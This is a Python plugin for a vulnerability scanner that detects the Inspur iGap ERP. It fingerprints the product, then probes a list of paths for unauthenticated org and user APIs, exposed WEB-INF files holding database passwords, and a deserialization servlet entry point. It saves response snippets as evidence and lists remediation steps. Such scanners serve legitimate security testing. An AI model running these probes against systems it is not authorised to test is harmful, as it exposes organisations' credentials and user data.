"""浪潮 iGap ERP 检测 POC

浪潮 iGap 是浪潮集团的旗舰 ERP 产品，在央企/大型国企中市场占有率最高
（国资委下属央企超过70%使用浪潮ERP），是国产 ERP 替代 SAP/Oracle 的主力。
覆盖：
  - 未授权访问 (管理接口)
  - 信息泄露 (配置文件/用户信息)
  - 反序列化入口
"""

from typing import Optional
from urllib.parse import urljoin

from modules.poc.base import BasePOC
from utils.logger import ScanResult
from core.config import SEVERITY_CRITICAL, SEVERITY_HIGH


class InspurIgapPOC(BasePOC):
    tags = ["inspur", "igap", "erp", "java", "info_leak", "yangqi", "cms"]
    name = "浪潮 iGap ERP 未授权/信息泄露"
    severity = SEVERITY_CRITICAL
    category = "信息泄露"

    FINGERPRINT_PATHS = [
        "/", "/igap/", "/igap/login",
        "/igap/index", "/igap/portal/",
        "/inspur/", "/igap/api/",
    ]

    VULN_PATHS = [
        # 管理接口
        ("/igap/api/org/list", ["org", "list", "dept"], "组织架构 API"),
        ("/igap/api/user/list", ["user", "list", "login"], "用户列表 API"),
        ("/igap/api/dept/tree", ["dept", "tree", "org"], "部门树 API"),
        # 敏感配置
        ("/igap/WEB-INF/web.xml", ["<servlet", "web-app"], "WEB-INF/web.xml 暴露"),
        ("/igap/WEB-INF/classes/application.yml", ["jdbc", "password", "datasource"], "应用配置 (application.yml)"),
        ("/igap/WEB-INF/classes/igap.properties", ["jdbc", "password", "driver"], "iGap 配置泄露"),
        # 未授权接口
        ("/igap/api/config/getAppConfig", ["config", "setting"], "应用配置 API"),
        ("/igap/api/monitor/server/info", ["server", "monitor", "jvm"], "服务器监控 API"),
        # 报表接口
        ("/igap/api/report/list", ["report", "list"], "报表列表 API"),
        ("/igap/servlet/IgapService", ["method", "params"], "iGap 服务 Servlet (反序列化入口)"),
    ]

    IG_INDICATORS = [
        "inspur", "Inspur", "浪潮",
        "igap", "iGap", "IGAP",
        "inspur.com",
        "/igap/",
    ]

    async def check(self) -> Optional[bool]:
        target = self.target.url.rstrip("/")

        is_igap = False
        for fp_path in self.FINGERPRINT_PATHS:
            url = urljoin(target, fp_path)
            resp = await self.http.get(url)
            if not resp:
                continue
            text = resp.get("text", "")
            headers = resp.get("headers", {})
            status = resp.get("status", 0)
            if status != 200:
                continue
            combined = text + str(headers)

            if any(ind.lower() in combined.lower() for ind in self.IG_INDICATORS):
                is_igap = True
                break

            for ck in resp.get("cookies", {}):
                if any(p in ck.upper() for p in ["IGAP_", "INSPUR", "LC_"]):
                    is_igap = True
                    break

            server = headers.get("Server", "")
            if "inspur" in server.lower() or "igap" in server.lower():
                is_igap = True
                break

            if is_igap:
                break

        if not is_igap:
            return None

        self.logger.log("  [Inspur] 检测到浪潮 iGap ERP，开始漏洞探测...")
        findings = []

        for path, keywords, desc in self.VULN_PATHS:
            url = urljoin(target, path)
            resp = await self.http.get(url, use_cache=False)
            if not resp:
                continue
            text = resp.get("text", "")
            status = resp.get("status", 0)

            if status == 200 and any(kw.lower() in text.lower() for kw in keywords):
                findings.append({"url": url, "desc": desc, "snippet": text[:400]})

        if findings:
            detail_lines = [f"浪潮 iGap ERP 存在 {len(findings)} 处敏感暴露："]
            for f in findings:
                detail_lines.append(f"  - {f['url']} -> {f['desc']}")

            self.logger.add_result(ScanResult(
                module="漏洞扫描",
                name=self.name,
                severity=SEVERITY_CRITICAL,
                target=target,
                detail="\n".join(detail_lines),
                evidence=findings[0]["snippet"],
                solution=(
                    "1. 更新浪潮 iGap 到最新安全补丁版本\n"
                    "2. 对所有 API 接口添加认证和授权\n"
                    "3. 限制 /igap/api/ 的外部访问（仅内网可访问）\n"
                    "4. 禁止直接访问 WEB-INF 目录\n"
                    "5. 配置 WAF 拦截未授权的 API 调用"
                ),
            ))
            return True

        self.logger.add_result(ScanResult(
            module="漏洞扫描",
            name=f"{self.name}（指纹确认）",
            severity=SEVERITY_HIGH,
            target=target,
            detail="确认目标为浪潮 iGap ERP，但未通过无危害探测确认具体漏洞。建议手工验证。",
            evidence="浪潮 iGap ERP 指纹已确认",
            solution="确认 iGap 版本后查找对应安全公告，更新到最新补丁版本",
        ))
        return True
